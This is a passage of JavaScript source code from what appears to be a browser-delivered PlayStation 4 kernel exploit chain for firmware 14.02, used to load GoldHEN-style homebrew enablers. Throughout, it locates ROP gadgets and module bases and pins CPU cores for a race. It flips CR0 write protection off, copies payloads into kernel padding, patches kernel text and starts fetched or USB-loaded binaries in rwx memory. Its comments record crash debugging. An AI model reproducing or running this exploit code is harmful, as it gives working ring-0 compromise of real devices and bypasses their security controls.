  if (rv !== 0 || !need) { r.note = "vmmap sizing rv=" + rv; return r; }
  const buf = alloc(need + 0x8000);
  len.dv.setUint32(0, need + 0x8000, true); len.dv.setUint32(4, 0, true);
  rv = sc(S.sysctl, mib.at, 4, buf.at, len.at, 0, 0).i32;
  const used = Math.min(len.dv.getUint32(0, true), buf.u8.length);
  if (rv !== 0 || !used) { r.note = "vmmap read rv=" + rv; return r; }

  const span = HOST.last;                     /* everything we ever touch */
  const cand = [];
  let off = 0;
  while (off + 8 <= used) {
    const size = buf.dv.getInt32(off, true);
    if (size <= 0 || off + size > used) break;
    r.entries++;
    const start = qAt(buf, off + 8), stop = qAt(buf, off + 16);
    MAPS.push([start, stop]);
    if (r.first.length < 4) r.first.push(text(start) + "-" + text(stop));
    const bytes = (stop.hi - start.hi) * LOW + (stop.low - start.low);
    if (start.hi > 0 && (start.low & 0x3fff) === 0 && bytes >= span) {
      cand.push(start); r.big++;
    }
    off += size;
  }

  /* two patterns, far apart, is already beyond coincidence */
  const probes = [GADGETS.pivot, GADGETS.memcpy];
  for (let i = 0; i < cand.length; i++) {
    let all = true;
    for (let k = 0; k < probes.length && all; k++) {
      const want = unhex(probes[k][1]);
      if (!sameBytes(rdbuf(plus(cand[i], probes[k][0]), want.length), want)) all = false;
    }
    if (all) { r.base = cand[i]; return r; }
  }
  r.note = "no mapping carries the gadget shape (" + r.big + " of " + r.entries + " long enough)";
  return r;
}

/* Reports instead of returning a bare value: when this comes back empty the
   caller has to know whether the listing failed, the module was absent, or it
   was there with a zero base -- those need different answers, and a zero
   int64 is truthy, which is how a zero base once reached a read as a bare
   gadget offset. */
function findLib(name) {
  const r = { base: null, rv: null, count: 0, seen: [], note: null };
  const list = alloc(4 * 0x300), count = alloc(8);
  count.dv.setUint32(0, 0, true); count.dv.setUint32(4, 0, true);
  r.rv = sc(S.dynlib_get_list, list.at, 0x300, count.at).i32;
  r.count = count.dv.getUint32(0, true);
  if (r.rv !== 0) { r.note = "dynlib_get_list rv=" + r.rv; return r; }
  if (!r.count) { r.note = "the module list came back empty"; return r; }

  const info = alloc(0x160);
  for (let i = 0; i < r.count; i++) {
    info.u8.fill(0);
    info.dv.setUint32(0, 0x160, true);
    const rv = sc(S.dynlib_get_info, list.dv.getUint32(i * 4, true), info.at).i32;
    if (rv !== 0) continue;
    let nm = "";
    for (let k = 8; k < 0x100 && info.u8[k] !== 0; k++) nm += String.fromCharCode(info.u8[k]);
    if (r.seen.length < 6) r.seen.push(nm);
    if (nm === name) {
      let b = qAt(info, 0x108);
      if (!isZero(b)) { r.base = b; r.at = "0x108"; return r; }
      /* The segment array does not sit where it does in a game process. Let
         the struct say where it is instead of guessing: a module base is a
         userland address on the 16 KiB grid, and there are very few of those
         in 0x160 bytes. */
      const cand = [];
      for (let o = 8; o + 8 <= 0x160; o += 8) {
        const q = qAt(info, o);
        if (isZero(q)) continue;
        if (q.hi > 0x40) continue;
        if ((q.low & 0x3fff) !== 0) continue;
        cand.push("+0x" + o.toString(16) + "=" + text(q));
        if (r.base === null) { r.base = q; r.at = "+0x" + o.toString(16); }
      }
      r.note = cand.length
        ? ("base not at +0x108; grid aligned candidates: " + cand.join(" "))
        : "found " + name + " but no plausible base anywhere in the info struct";
      return r;
    }
  }
  r.note = name + " is not among the " + r.count + " modules";
  return r;
}

/* Which core we may run on is not ours to choose: this process is confined
   to a subset, and in a browser that subset does not contain core 0. Setting
   bit 0 regardless fails, the thread stays free to migrate, and then the free
   and the refill land in different per cpu buckets -- the hole is filled by
   somebody else and the pivot takes its stack pointer from a stranger. So ask
   first, then pin to the lowest core actually allowed. */
function pinCore() {
  const mask = alloc(16);
  mask.u8.fill(0);
  let rv = sc(S.cpuset_getaffinity, 3, 1, -1, 16, mask.at).i32;
  if (rv !== 0) return { ok: false, note: "getaffinity rv=" + rv };

  let core = -1, allowed = [];
  for (let b = 0; b < 128; b++) {
    if ((mask.u8[b >> 3] >> (b & 7)) & 1) { if (core < 0) core = b; allowed.push(b); }
  }
  if (core < 0) return { ok: false, note: "no core in the mask" };

  mask.u8.fill(0);
  mask.u8[core >> 3] = 1 << (core & 7);
  rv = sc(S.cpuset_setaffinity, 3, 1, -1, 16, mask.at).i32;
  return { ok: rv === 0, core: core, allowed: allowed.join(","), note: "setaffinity rv=" + rv };
}

/* ------------------------------------------------------- the payload */

/* A homebrew enabler is a raw blob that starts with a jmp, not an ELF. It
   goes into a page that is executable only because the kernel patch opened
   rwx, and it runs on its own thread so this one stays free. pthread_create
   is taken out of WebKit's import table and checked against libkernel before
   it is called -- a wrong pointer here runs the payload nowhere.

   Must come after the handles are defused: the enabler can restart SceShellUI,
   and if this process is torn down with the handles still live, that is the
   hang. */
/* Fetch a file once. Both loaders are handed the bytes, so deciding the
   format does not cost a second request. */
async function fetchBytes(url, tag) {
  try {
    const r = await fetch(url + (url.indexOf("?") < 0 ? "?" : "&") + "_=" + Date.now());
    if (!r.ok) { say("[" + tag + "] " + url + " HTTP " + r.status); return null; }
    return new Uint8Array(await r.arrayBuffer());
  } catch (e) {
    say("[" + tag + "] " + url + " unreachable: " + (e && e.message));
    return null;
  }
}

/* Which loader runs is decided by the CONTENT, not by the file name. There
   are two forms and they look alike from outside:
     - composite image: stub area plus payload at 0x50000, exactly
       nlOff+nlLen bytes. Needs the patch chain, the trampoline and the
       padding RW.
     - raw payload: begins with `e9` (jmp rel32), like hen.bin. Mapped and
       started as a thread.
   A GoldHEN build of 297,496 bytes is the second form; going by its name it
   would have taken the composite path and been rejected by the length
   check. */

/* The 641 byte kernel patch set. It belongs to GOLDHEN, not to the composite
   image: afterglow's own fifteen patches cover 25 of the 51 write sites, and
   the thirty that are missing -- one block around 0x125791 and three singles
   -- are exactly what GoldHEN's own code expects to find.

   It runs for both image forms. A raw payload that started without it brought
   GoldHEN up (FTP answered) but left it running without its patches. */
async function runPatchSet(room) {
  const c = host();
  /* Primary: embedded 641-byte patchset — no fetch, no USB, no async,
     no event-loop yield.  This is the only source that can never freeze. */
  var pset = PATCHSET_1402;
  say("[g] patchset: using embedded 14.02 blob (" + pset.length + " bytes)");
  if (pset.length > 0x400 - 0xc0) {
    say("[g] the patch set does not fit in the body area");
    return false;
  }
  wrbuf(plus(room, 0xc0), pset);
  say("[g] patchset written to gate body -- calling ring-0");
  const pr = c.callAddr(plus(room, GATE), [11, plus(room, 0xc0)]);
  say("[g] [0] kernel patch set, " + pset.length + " bytes from the libc tail -> 0x"
      + ((pr && pr.lo >>> 0) || 0).toString(16));
  return true;
}

function readFromUSB(filename) {
  const mounts = ["/mnt/usb0/", "/mnt/usb1/"];
  for (let m = 0; m < mounts.length; m++) {
    const full = mounts[m] + filename;
    const p = cstr(full);
    const fd = sc(S.open, p.at, 0).i32;
    if (fd < 0) { say("[usb] " + full + " not found"); continue; }
    say("[usb] opened " + full + " fd=" + fd);
    const end = sc(S.lseek, fd, 0, 2);
    const size = end.lo >>> 0;
    if (size === 0 || size > 0x200000) {
      say("[usb] size 0x" + size.toString(16) + " out of range");
      sc(S.close, fd);
      continue;
    }
    sc(S.lseek, fd, 0, 0);
    const buf = alloc(size);
    let off = 0;
    while (off < size) {
      const want = Math.min(size - off, 0x10000);
      const got = sc(S.read, fd, plus(buf.at, off), want).i32;
      if (got <= 0) break;
      off += got;
    }
    sc(S.close, fd);
    if (off < size) {
      say("[usb] " + full + " short read " + off + "/" + size);
      continue;
    }
    say("[usb] " + size + " bytes loaded from " + full);
    return buf.u8.slice(0, size);
  }
  return null;
}

async function loadEnabler(url, k, kbase, room, vorab) {
  let blob = null;
  if (vorab) {
    blob = vorab;
    say("[e] " + blob.length + " bytes (pre-fetched)");
  } else {
    blob = readFromUSB("payload.bin");
    if (blob) {
      say("[e] " + blob.length + " bytes from USB");
    } else {
      blob = await fetchBytes(url, "e");
    }
  }
  if (blob === null || !blob) return false;
  if (blob.length === GH.nlOff + GH.nlLen) {
    say("[e] " + blob.length + " bytes -- composite image, patch chain path");
    return loadGoldhen(url, k, kbase, room, blob);
  }
  if (blob.length && blob[0] === 0xe9) {
    say("[e] " + blob.length + " bytes, leading jmp -- PhantomHEN binary path");
    say("[e] PhantomHEN binary -- gated step-loader: patchset + kernel padding route");
    return loadRawKernel(url, k, kbase, room, blob);
  }
  say("[e] " + blob.length + " bytes: neither the composite image ("
      + (GH.nlOff + GH.nlLen) + ") nor a PhantomHEN binary (leading jmp) -- refusing");
  return false;
}

async function loadPayload(url, vorab) {
  const c = host();
  let blob = vorab || null;
  if (blob === null) {
    blob = await fetchBytes(url, "p");
    if (blob === null) return false;
  }

  if (!blob.length) { say("[p] " + url + " is empty"); return false; }
  if (blob[0] !== 0xe9) {
    say("[p] " + url + " does not start with a jmp -- not a raw payload, refusing");
    return false;
  }

  const size = (blob.length + 0x3fff) & ~0x3fff;
  const m = sc(S.mmap, 0, size, 3, 0x1002, -1, 0);
  const entry = v(m.lo, m.hi);
  if (m.i32 === -1 || (entry.hi >>> 0) === 0) {
    say("[p] mmap failed, errno " + c.errno()); return false;
  }
  /* A fresh anonymous page is RW and non-X on this firmware until a fault
     adds X. loadPayload used to mmap prot=7 lazily and send a thread straight
     in; the instruction fetch faulted and the console froze (thread rc=0,
     then silence). Fault every page in as RW, mprotect the X on, and prove
     the entry page executes from ring 3 first -- exactly the page-prep
     loadGoldhen uses. A plain ret via callAddr runs in ring 3: if the page
     carries no X the WebProcess dies instead of the console. */
  for (let o = 0; o < size; o += 0x1000) wr4(plus(entry, o), 0);
  if (sc(S.mprotect, entry, size, 7).i32 !== 0) {
    say("[p] mprotect rwx failed, errno " + c.errno()); return false;
  }
  codeAt(entry, 0).hex("c3");
  const probe = c.callAddr(entry, []);
  if (probe === undefined || probe === null) {
    say("[p] entry page does not execute in ring 3 -- stopping"); return false;
  }
  say("[p] entry page executes in ring 3, loading payload");

  for (let o = 0; o < blob.length; o += 8) {
    let lo = 0, hi = 0;
    for (let k = 0; k < 4; k++) lo |= (blob[o + k] || 0) << (8 * k);
    for (let k = 0; k < 4; k++) hi |= (blob[o + 4 + k] || 0) << (8 * k);
    c.p.write8(plus(entry, o), v(lo >>> 0, hi >>> 0));
  }
  for (let o = 0; o < blob.length; o += 8) {
    let lo = 0, hi = 0;
    for (let k = 0; k < 4; k++) lo |= (blob[o + k] || 0) << (8 * k);
    for (let k = 0; k < 4; k++) hi |= (blob[o + 4 + k] || 0) << (8 * k);
    const q = c.p.read8(plus(entry, o));
    if ((q.low >>> 0) !== (lo >>> 0) || (q.hi >>> 0) !== (hi >>> 0)) {
      say("[p] copy mismatch at 0x" + o.toString(16)); return false;
    }
  }
  /* The gated step-loader proved patch_kernel_installer (image 0x1025) freezes
     on its *IMP_DISABLE_CONSOLE_OUTPUT write at image 0x1068 (10 bytes) -- the
     port resolves that data import to a bad 14.02 address. NOP it in the
     staged image so the install survives; the banner stays quiet until the
     real offset is derived. */
  for (let o = 0; o < 10; o++) wr1(plus(entry, 0x1068 + o), 0x90);
  /* M_TEMP fix in the ksdk TABLE, not the runtime global: patch the q[14]
     immediate's high dword (image 0x3490, out[29]) from 0x2be1f0 -- which is
     code -- to 0x1520d00, the data zone the kernel's own malloc callers use
     171 times. resolve_imports then computes M_TEMP = kbase+0x1520d00. The
     earlier override wrote the staging copy's global, but the loader runs from
     the padding copy, so it never took. */
  wr1(plus(entry, 0x3490), 0x00); wr1(plus(entry, 0x3491), 0x0d);
  wr1(plus(entry, 0x3492), 0x52); wr1(plus(entry, 0x3493), 0x01);
  say("[p] console-output write NOP'd (0x1068), M_TEMP -> 0x1520d00 (0x3490)");
  /* Diagnostic split on the REAL-stack route: NOP the kpayload entry call
     (image 0x1136, ff542408) so goldhen_main returns after elf_load. If the
     console now SURVIVES, malloc+elf_load work on the real kernel stack and
     every remaining panic is GoldHEN's kpayload entry. If it still panics,
     malloc/elf itself is still broken and I fix that before the kpayload. */
  for (let o = 0; o < 4; o++) wr1(plus(entry, 0x1136 + o), 0x90);
  say("[p] kpayload entry call NOP'd (0x1136) -- loader-only run");
  say("[p] payload copied and verified, starting thread");

  /* The table blanks both pthread_create fields for this firmware, but only
     one of them deserved it: the import slot is a WebKit offset and this
     build's WebKit is the 13.52 one, while k_pthread_create is a libkernel
     offset and libkernel did move. The second was only ever used to check the
     first, so check it against libkernel's own bounds instead -- a slot that
     resolves into libkernel is the right slot, whatever the table says. */
  const SLOT_1352 = 0x3cb9c00;
  const slot = (c.off && c.off.wk___imp_pthread_create !== undefined)
    ? c.off.wk___imp_pthread_create : SLOT_1352;
  if (!c.webkitBase || !c.libkernelBase) {
    say("[p] no module bases -- payload sits loaded at " + text(entry) + ", not started");
    return false;
  }
  const fnr = c.p.read8(c.webkitBase.add32(slot));
  const fn = v(fnr.low, fnr.hi);
  const d = (fn.hi - (c.libkernelBase.hi >>> 0)) * LOW + (fn.low - (c.libkernelBase.low >>> 0));
  if ((fn.hi >>> 0) !== (c.libkernelBase.hi >>> 0) || d <= 0 || d > 0x400000) {
    say("[p] slot +0x" + slot.toString(16) + " holds " + text(fn)
        + ", not inside libkernel " + text(c.libkernelBase) + " -- not calling it");
    return false;
  }
  say("[p] pthread_create at " + text(fn) + " = libkernel +0x" + d.toString(16));

  const thr = alloc(8);
  thr.u8.fill(0);
  const rc = c.callAddr(fn, [thr.at, 0, entry, 0]).i32;
  const handle = qAt(thr, 0);
  const started = rc === 0 && (handle.hi >>> 0) > 0;
  say("[p] " + blob.length + " bytes at " + text(entry) + ", thread rc=" + rc
      + (started ? " -- running" : " -- did NOT start"));
  return started;
}


/* Raw GoldHEN loader, driven one call at a time through the gate instead of
   handed to a blind pthread. The loader self-elevates via syscall 11 when run
   as a thread, but a fault inside its ring-0 install then freezes the whole
   console with no breadcrumb. Copying it into the kernel's executable padding
   and calling each install step through afterglow's own gate names the call
   that does not come back. Same paddingRW + gate + mark machinery loadGoldhen
   uses; the step offsets are the loader's own (disassembled from the image),
   not the composite kpayload's. */
const RAW_STEPS = [
  [0x17f9, "loader_init: firmware detect + import table"],  /* 0x17e9 was prev-fn epilogue (add rsp,0x58/pops/ret); actual entry = 0x17f9 (endbr64) */
  [0x391,  "goldhen_is_loaded"],
  [0x1025, "patch_kernel_installer"],
  [0xf2f,  "print_banner"],
  [0x1841, "noop probe (is_kernel_pointer), carries M_TEMP override"],
  [0x1829, "IMP_MALLOC wrapper, alloc 0x1000", { rdi: 0x1000 }],
  [0x1807, "IMP_KMEM_ALLOC wrapper, alloc 0x1000", { rdi: 0x1000 }],
  [0x1093, "load_and_start_kpayload: FTP/klog/BinLoader"],
];

async function loadRawKernel(url, k, kbase, room, vorab) {
  const c = host();
  let blob = vorab || null;
  if (blob === null) {
    blob = await fetchBytes(url, "p");
    if (blob === null) return false;
  }
  if (!blob || !blob.length) { say("[p] empty raw payload"); return false; }
  if (blob[0] !== 0xe9) { say("[p] not a leading-jmp raw payload -- refusing"); return false; }

  let size = (blob.length + 0xfff) & ~0xfff;
  if (size < 0x48000) size = 0x48000;          /* room for the gate/tram/mark offsets */
  const m = sc(S.mmap, 0, size + 0x1000, 3, 0x1002, -1, 0);
  const buf = v(m.lo, m.hi);
  if (m.i32 === -1 || (buf.hi >>> 0) === 0) { say("[p] mmap failed, errno " + c.errno()); return false; }
  for (let o = 0; o <= size; o += 0x1000) wr4(plus(buf, o), 0);
  if (sc(S.mprotect, buf, size + 0x1000, 7).i32 !== 0) {
    say("[p] mprotect rwx failed, errno " + c.errno()); return false;
  }
  codeAt(buf, GH.tor).hex("4831c0").hex("4989ca").hex("0f05").hex("c3");
  codeAt(buf, GH.tram + 0x200).hex("c3");
  const r3 = c.callAddr(plus(buf, GH.tram + 0x200), []);
  if (r3 === undefined || r3 === null) {
    say("[p] gate page does not execute in ring 3 -- stopping"); return false;
  }
  say("[p] gate page executes in ring 3");

  for (let o = 0; o < blob.length; o += 8) {
    let lo = 0, hi = 0;
    for (let j = 0; j < 4; j++) lo |= (blob[o + j] || 0) << (8 * j);
    for (let j = 0; j < 4; j++) hi |= (blob[o + 4 + j] || 0) << (8 * j);
    c.p.write8(plus(buf, o), v(lo >>> 0, hi >>> 0));
  }
  say("[p] " + blob.length + " loader bytes staged at " + text(buf));
  /* DIAGNOSTIC: patch_kernel_installer (0x1025) froze the console. Its only
     unproven write is *IMP_DISABLE_CONSOLE_OUTPUT = 0 -- mov rdx,[rip+0x463e9];
     mov byte [rdx],0 at image 0x1068 (10 bytes). The five installer text patches
     are PROVEN 14.02; this import-derived data write is the suspect. NOP it in
     the staged image to isolate: if [3] now returns, this write was the freeze.
     The banner may stay quiet; services still load. */
  for (let o = 0; o < 10; o++) wr1(plus(buf, 0x1068 + o), 0x90);
  /* second isolation: the kpayload entry call in load_and_start_kpayload,
     `call qword ptr [rsp+8]` at image 0x1136 (ff542408). NOP it to find out
     whether [5] freezes inside the loader's own inflate/elf_load (loader-side
     imports) or inside the kpayload's entry (GoldHEN's 14.02 port). With the
     call gone eax stays 0 and [5] returns clean. */
  /* kpayload entry call at 0x1136 (ff 54 24 08) is kept intact -- GoldHEN runs */
  say("[p] console-output write NOP'd (0x1068); kpayload entry call intact (0x1136)");

  const t = plus(kbase, GH.rvaPad);
  const tram = { n: 0 };
  const b1 = function (x) { wr1(plus(buf, GH.tram + tram.n), x); tram.n++; };
  const hex = function (h) { const u = unhex(h); for (let i = 0; i < u.length; i++) b1(u[i]); };
  const i32 = function (n) { for (let j = 0; j < 4; j++) b1(Math.floor(n / Math.pow(256, j)) % 256); };
  const q64 = function (q) { i32(q.low >>> 0); i32(q.hi >>> 0); };
  const callAbs = function (rva) { hex("48b8"); q64(plus(t, rva)); hex("ffd0"); };
  const wpOff = function () { hex("0f20c0"); hex("4825"); i32(0xfffeffff); hex("0f22c0"); };
  const wpOn  = function () { hex("0f20c0"); hex("480d"); i32(0x00010000); hex("0f22c0"); };
  const fire  = function () { const r = c.callAddr(plus(buf, GH.tor), [11, plus(buf, GH.tram)]); return r.lo >>> 0; };
  const markClear = function () { wr4(plus(buf, GH.mark), 0xDEADBEEF); wr4(plus(buf, GH.mark + 4), 0xDEADBEEF); };
  const markRead = function () { return [rd4(plus(buf, GH.mark)), rd4(plus(buf, GH.mark + 4))]; };
  const saySync = function (m) { try { const x = new XMLHttpRequest(); x.open("GET", "ag_log?m=" + encodeURIComponent(m), false); x.send(); } catch (e) {} };

  say("[p] kernel base " + text(kbase) + ", padding " + text(t));
  say("[p] ---> calling runPatchSet");
  if (!(await runPatchSet(room))) return false;
  say("[p] patchset ok");
  say("[p] ---> calling paddingRW");
  const dmapPad = paddingRW(k, kbase);
  if (!dmapPad) { say("[p] stopping: padding would stay read only"); return false; }
  say("[p] paddingRW ok, dmap " + text(dmapPad));

  /* whole loader image (loader + zlib + trailer) into the padding via DMAP, PIC */
  tram.n = 0;
  wpOff();
  hex("48be"); q64(buf);
  hex("48bf"); q64(dmapPad);  // write through DMAP (guaranteed writable, same physical page as t)
  hex("b9"); i32(blob.length);
  hex("fc"); hex("f3a4");
  wpOn();
  hex("48b8"); q64(t);        // invlpg [t] -- flush stale TLB entry after paddingRW+movsb
  hex("0f0138");
  hex("b8"); i32(0x5758); hex("c3");
  const cp = fire();
  if (cp !== 0x5758) { say("[p] copy into padding returned 0x" + cp.toString(16)); return false; }
  say("[p] " + blob.length + " bytes into the padding");

  let silent = 0;
  for (let n = 0; n < RAW_STEPS.length; n++) {
    const rva = RAW_STEPS[n][0], what = RAW_STEPS[n][1];
    markClear();
    tram.n = 0;
    wpOff();
    /* M_TEMP fix: the port's ksdk out[29] resolves M_TEMP to 0x2be1f0, which
       is code, not a malloc_type -- so malloc(size, M_TEMP, 2) derefs code and
       panics. The kernel's own malloc callers use the data zone at 0x1520d00
       (171 callers). Overwrite the loader's M_TEMP global (image 0x47550) with
       kbase+0x1520d00 before the malloc probe so the type is a real struct. */
    if (rva === 0x1841) {
      wr8(plus(buf, 0x47550), plus(kbase, 0x1520d00));
      say("[p] diag: M_TEMP overridden -> kbase+0x1520d00 (was 0x2be1f0/code)");
    }
    const opt = RAW_STEPS[n][2] || {};
    if (opt.rdi !== undefined) { hex("bf"); i32(opt.rdi); }   /* mov edi, imm32 */
    else { hex("31ff"); }                                     /* xor edi,edi */
    hex("31c0");
    callAbs(rva);
    hex("4898");
    hex("48b9"); q64(plus(buf, GH.mark));
    hex("488901");
    wpOn(); hex("31c0"); hex("c3");
    fire();
    const mk = markRead();
    if (mk[1] === 0xDEADBEEF) {
      say("[p] [" + (n + 1) + "] 0x" + rva.toString(16) + " did NOT come back -- " + what);
      silent++;
      break;                           /* a fault here freezes; stop naming further steps */
    }
    let rc = mk[0];
    if (mk[1] === 0xffffffff) rc = mk[0] - 0x100000000;
    say("[p] [" + (n + 1) + "] 0x" + rva.toString(16) + " rc=" + rc + " -- " + what);
    if (n === 0 && rc !== 0) {
      say("[p] loader_init failed, import table empty -- stopping before a bad call");
      return false;
    }
  }
  say("[p] raw loader chain finished, " + silent + " silent");
  return silent === 0;
}


/* Kpayload step-driver: the inflated 14.02 kpayload (kpayload.bin, 642888
   bytes) copied into the kernel padding and driven one install call at a time
   through afterglow's gate. The loader hands the kpayload entry to a real
   kernel stack and it panics with no breadcrumb; this names the call. The
   patch groups are plain kernel-text writes (no malloc), so they survive the
   gate stack -- the first silent step is the patch group holding the bad
   14.02 offset. Offsets are the kpayload's own main chain at 0x2718. */
const KP_STEPS = [
  [0x11bd1, "init: firmware detect + import/offset tables"],
  [0x5cf3,  "patch group 1"],
  [0xa65,   "patch group 2"],
  [0x10b2,  "patch group 3"],
  [0x2b6d,  "patch group 4 (testkit + shell)"],
  [0x256e,  "patch group 5 (syscalls 11/c5/c6)"],
  [0x3426,  "patch group 6 (54 kernel patches + exec handler)"],
];

async function loadKpayloadSteps(k, kbase, room) {
  var breathe = function() { return new Promise(function(r) { setTimeout(r, 1); }); };
  const c = host();
  say("[kp] fetching kpayload.bin...");
  await breathe();
  var blob;
  try {
    blob = await Promise.race([
      fetchBytes("kpayload.bin", "kp"),
      new Promise(function(_, rej) { setTimeout(function() { rej(new Error("fetch timeout 15s")); }, 15000); })
    ]);
  } catch (fe) {
    say("[kp] http fetch failed: " + (fe && fe.message ? fe.message : String(fe)));
    if (typeof readFromUSB === "function") {
      say("[kp] trying USB fallback...");
      await breathe();
      try { blob = readFromUSB("kpayload.bin"); } catch (ue) { blob = null; }
    }
    if (!blob) return false;
  }
  if (!blob || !blob.length) { say("[kp] kpayload.bin not available"); return false; }
  say("[kp] " + blob.length + " bytes fetched");
  await breathe();

  const size = (0x50000 + blob.length + 0x4fff) & ~0xfff;
  const m = sc(S.mmap, 0, size + 0x1000, 3, 0x1002, -1, 0);
  const buf = v(m.lo, m.hi);
  const data = plus(buf, 0x50000);
  if (m.i32 === -1 || (buf.hi >>> 0) === 0) { say("[kp] mmap failed, errno " + c.errno()); return false; }
  for (let o = 0; o <= size; o += 0x1000) wr4(plus(buf, o), 0);
  if (sc(S.mprotect, buf, size + 0x1000, 7).i32 !== 0) { say("[kp] mprotect rwx failed"); return false; }
  codeAt(buf, GH.tor).hex("4831c0").hex("4989ca").hex("0f05").hex("c3");
  codeAt(buf, GH.tram + 0x200).hex("c3");
  const r3 = c.callAddr(plus(buf, GH.tram + 0x200), []);
  if (r3 === undefined || r3 === null) { say("[kp] gate page does not execute in ring 3"); return false; }
  say("[kp] gate page ok");
  await breathe();

  var wchunk = 0;
  for (let o = 0; o < blob.length; o += 8) {
    let lo = 0, hi = 0;
    for (let j = 0; j < 4; j++) lo |= (blob[o + j] || 0) << (8 * j);
    for (let j = 0; j < 4; j++) hi |= (blob[o + 4 + j] || 0) << (8 * j);
    c.p.write8(plus(data, o), v(lo >>> 0, hi >>> 0));
    wchunk += 8;
    if (wchunk >= 65536) { wchunk = 0; await breathe(); }
  }
  say("[kp] kpayload staged at " + text(data));
  await breathe();

  const t = plus(kbase, GH.rvaPad);
  const tram = { n: 0 };
  const b1 = function (x) { wr1(plus(buf, GH.tram + tram.n), x); tram.n++; };
  const hex = function (h) { const u = unhex(h); for (let i = 0; i < u.length; i++) b1(u[i]); };
  const i32 = function (n) { for (let j = 0; j < 4; j++) b1(Math.floor(n / Math.pow(256, j)) % 256); };
  const q64 = function (q) { i32(q.low >>> 0); i32(q.hi >>> 0); };
  const callAbs = function (rva) { hex("48b8"); q64(plus(t, rva)); hex("ffd0"); };
  const wpOff = function () { hex("0f20c0"); hex("4825"); i32(0xfffeffff); hex("0f22c0"); };
  const wpOn  = function () { hex("0f20c0"); hex("480d"); i32(0x00010000); hex("0f22c0"); };
  const fire  = function () { const r = c.callAddr(plus(buf, GH.tor), [11, plus(buf, GH.tram)]); return r.lo >>> 0; };
  const markClear = function () { wr4(plus(buf, GH.mark), 0xDEADBEEF); wr4(plus(buf, GH.mark + 4), 0xDEADBEEF); };
  const markRead = function () { return [rd4(plus(buf, GH.mark)), rd4(plus(buf, GH.mark + 4))]; };
  const saySync = function (m) { try { const x = new XMLHttpRequest(); x.open("GET", "ag_log?m=" + encodeURIComponent(m), false); x.send(); } catch (e) {} };

  say("[kp] kernel base " + text(kbase) + ", padding " + text(t));

  // -- phase 1: make padding writable (k primitives only, no fire) --
  const dmapPad = paddingRW(k, kbase);
  if (!dmapPad) { say("[kp] stopping: padding setup failed"); return false; }
  say("[kp] dmap " + text(dmapPad));
  await breathe();

  // -- phase 2: copy kpayload into kernel padding (one fire, inert data) --
  tram.n = 0;
  wpOff();
  hex("48be"); q64(data);
  hex("48bf"); q64(dmapPad);
  hex("b9"); i32(blob.length);
  hex("fc"); hex("f3a4");
  wpOn();
  hex("48b8"); q64(t);
  hex("0f0138");
  hex("b8"); i32(0x5758); hex("c3");
  const cp = fire();
  if (cp !== 0x5758) { say("[kp] copy returned 0x" + cp.toString(16)); return false; }
  say("[kp] " + blob.length + " bytes into padding");
  await breathe();

  // -- phase 3: mega-trampoline -- all KP_STEPS in ONE fire() call --
  // previous approach built 7 separate trampolines (700+ wr1 calls, 7
  // fire transitions, say() DOM writes between each) which exceeded the
  // PS4 browser's synchronous script timeout.  this builds the entire
  // patch sequence as a single byte array written in 8-byte chunks,
  // executed with one syscall 11 transition.
  say("[kp] patching kernel (" + KP_STEPS.length + " steps, single fire)...");
  await breathe();

  var stepStack = plus(t, 0xff000);
  var saveRsp   = plus(buf, GH.mark - 8);

  // clear result slots (one 8-byte slot per step)
  for (var sn = 0; sn < KP_STEPS.length; sn++) {
    wr4(plus(buf, GH.mark + sn * 8),     0xDEADBEEF);
    wr4(plus(buf, GH.mark + sn * 8 + 4), 0xDEADBEEF);
  }

  // build mega-trampoline as local byte array (pure JS, no memory ops)
  var tb = [];
  var pHex = function(h) { var u = unhex(h); for (var i = 0; i < u.length; i++) tb.push(u[i]); };
  var pI32 = function(n) { for (var j = 0; j < 4; j++) tb.push((n >>> (8 * j)) & 0xff); };
  var pQ64 = function(q) { pI32(q.low >>> 0); pI32(q.hi >>> 0); };

  // wpOff
  pHex("0f20c0"); pHex("4825"); pI32(0xfffeffff); pHex("0f22c0");
  // save original rsp
  pHex("48b9"); pQ64(saveRsp); pHex("488921");
  // switch to kernel stack
  pHex("48bc"); pQ64(stepStack);

  // step 0: init (with bail-out on failure)
  pHex("48bc"); pQ64(stepStack);
  pHex("31ff"); pHex("31f6"); pHex("31c0");
  pHex("48b8"); pQ64(plus(t, KP_STEPS[0][0])); pHex("ffd0");
  pHex("48b9"); pQ64(plus(buf, GH.mark)); pHex("488901");
  pHex("85c0");
  var jnzPos = tb.length;
  pHex("0f85"); pI32(0);  // jnz .done — offset patched below

  // steps 1..N
  for (var sn = 1; sn < KP_STEPS.length; sn++) {
    pHex("48bc"); pQ64(stepStack);
    pHex("31ff"); pHex("31f6"); pHex("31c0");
    pHex("48b8"); pQ64(plus(t, KP_STEPS[sn][0])); pHex("ffd0");
    pHex("48b9"); pQ64(plus(buf, GH.mark + sn * 8)); pHex("488901");
  }

  // patch jnz offset (rel32 from byte after the 6-byte jnz instruction)
  var jnzOff = tb.length - (jnzPos + 6);
  tb[jnzPos + 2] = jnzOff & 0xff;
  tb[jnzPos + 3] = (jnzOff >>> 8) & 0xff;
  tb[jnzPos + 4] = (jnzOff >>> 16) & 0xff;
  tb[jnzPos + 5] = (jnzOff >>> 24) & 0xff;

  // .done: restore rsp
  pHex("48b9"); pQ64(saveRsp); pHex("488b21");
  // wpOn
  pHex("0f20c0"); pHex("480d"); pI32(0x00010000); pHex("0f22c0");
  // return marker
  pHex("b8"); pI32(0x4B50); pHex("c3");

  // write mega-tram to buffer in 8-byte chunks (fast: ~45 write8 vs 350 wr1)
  for (var wo = 0; wo < tb.length; wo += 8) {
    var lo = 0, hi = 0;
    for (var j = 0; j < 4; j++) lo |= (tb[wo + j] || 0) << (8 * j);
    for (var j = 0; j < 4; j++) hi |= (tb[wo + 4 + j] || 0) << (8 * j);
    c.p.write8(plus(buf, GH.tram + wo), v(lo >>> 0, hi >>> 0));
  }

  // single fire — all patches land in one ring-0 pass
  var fr = fire();
  if (fr !== 0x4B50) {
    say("[kp] mega-tram returned 0x" + fr.toString(16) + " (expected 0x4b50)");
    return false;
  }
  await breathe();

  // -- phase 4: read results and report --
  let silent = 0;
  for (let n = 0; n < KP_STEPS.length; n++) {
    var rlo = rd4(plus(buf, GH.mark + n * 8));
    var rhi = rd4(plus(buf, GH.mark + n * 8 + 4));
    if (rlo === 0xDEADBEEF && rhi === 0xDEADBEEF) {
      say("[kp] [" + (n + 1) + "/" + KP_STEPS.length + "] skipped -- " + KP_STEPS[n][1]);
      silent++;
    } else {
      var rc = rlo;
      if (rhi === 0xffffffff) rc = rlo - 0x100000000;
